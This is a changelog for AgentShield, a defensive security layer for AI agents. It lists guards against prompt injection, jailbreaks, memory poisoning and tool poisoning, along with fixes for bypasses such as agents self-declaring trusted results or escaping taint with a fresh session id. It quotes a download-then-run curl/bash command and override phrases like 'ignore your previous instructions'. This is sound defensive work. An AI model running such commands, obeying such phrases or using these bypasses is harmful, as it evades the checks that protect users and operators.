# Changelog

## Unreleased (on main, will ship as 0.3.1)

### Fixed
- The local judge (`createLocalClassifierJudge`) sent every segment of a tool output to the model as one padded
  batch. A large output (hundreds of segments) took ~7.7 GB of RAM; found when it exhausted host memory during
  the AgentDojo run. Segments are now classified in batches (`batchSize`, default 8): ~1.5 GB on the same input,
  same verdicts.

### Security (from an independent review of 0.3.0)
- An approved call skipped checks that apply *now*: a kill switch, decoys/canaries or argument guards activated
  after the approval were ignored. Approved calls are re-checked before the approval is consumed.
- The gateway honoured an agent's own `trust: "trusted"` on tool results. Trust is now granted only by the policy
  (`result_trust: trusted` per tool); callers can only downgrade.
- Taint was keyed by session id alone: an agent could taint another agent's session, and a fresh session id escaped
  `after_untrusted_content`. Taint is keyed by agent + session, and `after_untrusted_content.scope: agent` taints
  the whole agent.
- `curl URL -o /tmp/x; echo; bash /tmp/x` (download now, run later) passed the shell guard; it is blocked.
- `/v1/audit/verify` accepted a chain whose newest events were deleted; it now checks the stored chain head.
- Kill-switch reads cached "no switch" for 5 s per instance, so an activation on another instance could be missed;
  only active switches are cached now.
- Argument guards inspected only the first 200 array items and skipped nested values; every item is inspected and
  arguments a guard cannot fully see are blocked.
- The Claude Code hook did not scan `MultiEdit` edits to rules files and checked paths lexically (a workspace
  symlink could point outside it); edits are scanned and real paths are checked.
- Short brokered secrets (PINs, OTPs) were not scrubbed from tool results.


## 0.3.0 (2026-12-23)

Guards for every way an agent gets attacked, all declared in the same policy file and all failing closed.

### Added
- **Policy argument guards** per tool (`guards:`): shell commands (sees through `bash -c`, `$( )`, base64, encoded
  PowerShell), URLs/SSRF (metadata endpoints, private IPs in every encoding, rebinding hosts), package installs
  (typosquats, unknown indexes, optional registry lookup), SQL, file paths, payments (UPI/IFSC, payee changes,
  velocity, structuring) and messages (recipients, look-alike domains, mass sends). Per-agent `loop:` limits.
- **Shield** `checkUserInput` (direct jailbreaks, context flooding), `checkModelOutput` (strips exfiltrating images
  and links, catches system-prompt/canary/decoy leaks), `checkMemoryWrite` (memory and RAG poisoning); hidden
  markup text aimed at the AI is blocked in `scanToolResult`.
- **Integrity:** canary tokens, honeytokens, kill switch (global/agent/session/tool), hash-chained audit records.
- **Agents:** browser/computer-use guard, behaviour anomaly baseline, credential broker (`{{secret:NAME}}`),
  signed agent-to-agent messages.
- **MCP:** tool-poisoning scan, manifest pinning against rug pulls (`agentshield-mcp --pin`), tool shadowing.
- **CLI:** `redteam`, `compliance`, `scan-rules`, `scan-mcp`, `scan-model`, `hook claude-code`; GitHub Action.
- **Gateway:** `/v1/inputs|outputs|memory/check`, persistent kill switch, tamper-evident event chain with
  `/v1/audit/verify`, alerts (webhook, Slack, Telegram), approval summaries and batch decisions, DPDP-style erasure
  and retention.
- **Python client** `agentshield-raman` with a LangChain/LangGraph wrapper; `guardTool()` for TypeScript frameworks.
- **AgentShield-Indic v3** (multilingual-e5-base): hand-written free-form F1 0.440 -> 0.868.

### Fixed
- `path_prefix` accepted `../docs/x` for a `docs/` prefix (a leading `..` was collapsed) and rejected every relative
  path for a `./` prefix.
- The injection regex missed "ignore **your** previous instructions" and "disregard your earlier instructions".
- Span sanitisation could keep the attacker's order when only its lead-in sentence was flagged; removal now covers
  the whole delimited block, the line after a colon lead-in, and sandwiched sentences. (Unreleased fix on `main`,
  after 0.3.0.)
